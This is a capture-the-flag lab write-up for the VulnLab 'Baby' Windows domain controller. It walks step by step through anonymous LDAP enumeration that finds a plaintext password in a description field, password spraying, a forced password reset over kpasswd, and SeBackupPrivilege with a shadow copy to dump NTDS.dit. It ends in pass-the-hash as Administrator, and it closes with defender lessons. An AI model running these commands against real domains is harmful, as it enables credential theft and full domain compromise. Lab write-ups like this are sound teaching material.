---
aliases: ["/writeups/vulnlab-baby/"]
title: "VulnLab — Baby"
date: 2026-11-29
side: "red"
summary: "An initial password sits in an LDAP description field, one account is stuck in STATUS_PASSWORD_MUST_CHANGE (reset it over kpasswd to log in), and SeBackupPrivilege plus a Volume Shadow Copy lets a low-priv user read NTDS.dit offline for the domain hashes."
tags: ["vulnlab", "active-directory", "ldap", "sebackupprivilege", "ntds", "shadow-copy"]
---
**Box:** Baby &nbsp;·&nbsp; **Platform:** VulnLab &nbsp;·&nbsp; **OS:** Windows (AD / `baby.vl`) &nbsp;·&nbsp; **Difficulty:** Easy &nbsp;·&nbsp; **IP:** 10.129.55.173

{{< figure src="solved.png" alt="HTB solved badge for Baby" class="solved-badge" >}}

Baby is the canonical "read the description field" box, with a twist on the way in and a clean privilege-escalation finish. A password leaks through LDAP, a `MUST_CHANGE` flag is turned from a wall into a key, and `SeBackupPrivilege` is used the way it's meant to be abused — to read `NTDS.dit` off a live DC without ever being admin.

## Core techniques

| Technique | Purpose |
| --- | --- |
| LDAP anonymous enumeration | Find misconfigured user attributes |
| Password in `description` | Classic AD info leak |
| `STATUS_PASSWORD_MUST_CHANGE` | Bypass logon restriction via `impacket-changepasswd` |
| WinRM access | Primary shell vector on modern Windows |
| `SeBackupPrivilege` abuse | Read any file (including `NTDS.dit`) without admin |
| Volume Shadow Copy (VSS) | Bypass file locks on a live DC |
| Offline `NTDS.dit` extraction | Get domain hashes without Domain Admin |

## Recon

```bash
sudo nmap -sV -sC 10.129.55.173
```

A domain controller for `baby.vl` — Kerberos, LDAP, SMB, RDP, and WinRM on 5985. SMB signing is required.

## LDAP enumeration — the leaked password

Querying users that have a `description` set, anonymously:

```bash
ldapsearch -x -H ldap://10.129.234.71 -b "dc=baby,dc=vl" \
  "(&(objectClass=user)(description=*))" sAMAccountName description
```

```text
# Teresa Bell, it, baby.vl
description: Set initial password to BabyStart123!
sAMAccountName: Teresa.Bell
```

An initial password sits in plaintext in a description field. Pull every username and spray it:

```bash
ldapsearch -x -H ldap://10.129.234.71 -b "dc=baby,dc=vl" -LLL "(objectClass=user)" \
  sAMAccountName | grep -v "^#" | grep sAMAccountName | awk '{print $2}' > users.txt

nxc smb 10.129.234.71 -u users.txt -p 'BabyStart123!' --continue-on-success
```

Every account fails — but the first user list was incomplete. Enumerating all object DNs surfaces two more accounts (`Ian.Walker`, `Caroline.Robinson`):

```bash
ldapsearch -x -H ldap://10.129.234.71 -b "dc=baby,dc=vl" -LLL "(objectClass=*)" dn > all_dns.txt
grep "OU=" all_dns.txt | awk -F '[=,]' '{print $2}' | sed 's/ /./g' > users_full.txt

nxc smb 10.129.234.71 -u users_full.txt -p 'BabyStart123!' --continue-on-success
```

```text
[-] baby.vl\Caroline.Robinson:BabyStart123! STATUS_PASSWORD_MUST_CHANGE
```

That status is the win, not a failure — the password is correct, the account just has to change it at next logon.

## Foothold — reset over kpasswd

Change the password via Kerberos, then log in over WinRM:

```bash
impacket-changepasswd 'baby.vl/Caroline.Robinson:BabyStart123!@10.129.234.71' \
  -newpass 'BamboBambo123!' -protocol kpasswd
# [*] Password was changed successfully.

evil-winrm -i 10.129.234.71 -u Caroline.Robinson -p 'BamboBambo123!'
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Desktop> cat user.txt
# 62f97***************************
```

## Privilege escalation — SeBackupPrivilege → NTDS.dit

Caroline holds `SeBackupPrivilege` and `SeRestorePrivilege`:

```text
*Evil-WinRM* PS C:\> whoami /priv
SeBackupPrivilege   Back up files and directories   Enabled
SeRestorePrivilege  Restore files and directories   Enabled
```

`SeBackupPrivilege` lets a process open any file for reading by passing `FILE_FLAG_BACKUP_SEMANTICS`, bypassing the DACL. The classic chain ([k4sth4/SeBackupPrivilege](https://github.com/k4sth4/SeBackupPrivilege)): create a Volume Shadow Copy so the locked `NTDS.dit` can be copied, back up `NTDS.dit` and the `SYSTEM` hive, exfiltrate both, and dump hashes offline.

With both files pulled to Kali over an SMB server, extract the domain hashes:

```bash
impacket-secretsdump -ntds ntds.dit -system SYSTEM local
```

```text
[*] Reading and decrypting hashes from ntds.dit
Administrator:500:aad3b435b51404eeaad3b435b51404ee:ee4457ae59f1e3fbd764e33d9cef123d:::
...
```

Pass-the-hash as Administrator and read root:

```bash
evil-winrm -i baby.vl -u Administrator -H 'ee4457ae59f1e3fbd764e33d9cef123d'
*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
# 512a9***************************
```

> Note: `SeBackupPrivilege` reads the file but doesn't bypass the live-file lock on `NTDS.dit` — that's what the Volume Shadow Copy is for. The DLL-based method (`SeBackupPrivilegeCmdLets.dll`) and the `reg save` of the SYSTEM hive together give you a consistent, offline-dumpable pair.

## What a defender should have caught

- **A password in a `description` field.** AD description/info attributes are readable by any authenticated — often any anonymous — principal. An `ldapsearch` sweep for non-empty `description`/`info` on user objects is a five-minute audit that would have caught this immediately.
- **`MUST_CHANGE` treated as a lockout.** A must-change flag doesn't protect an account whose password is already known — the attacker simply sets a new one over kpasswd. The real control is not leaking the initial password in the first place, and forcing change *before* the account is usable, not relying on the flag.
- **`SeBackupPrivilege` on a non-admin account.** Backup operator rights are effectively "read any file," including `NTDS.dit`. Keep that privilege off interactive user accounts, and reserve it for genuine, monitored backup identities.
- **No detection on shadow-copy creation or NTDS access.** A low-privilege user creating a Volume Shadow Copy and touching `NTDS.dit` is a loud, high-signal sequence (VSS events, file-system auditing on the NTDS path) that a SOC should alert on.
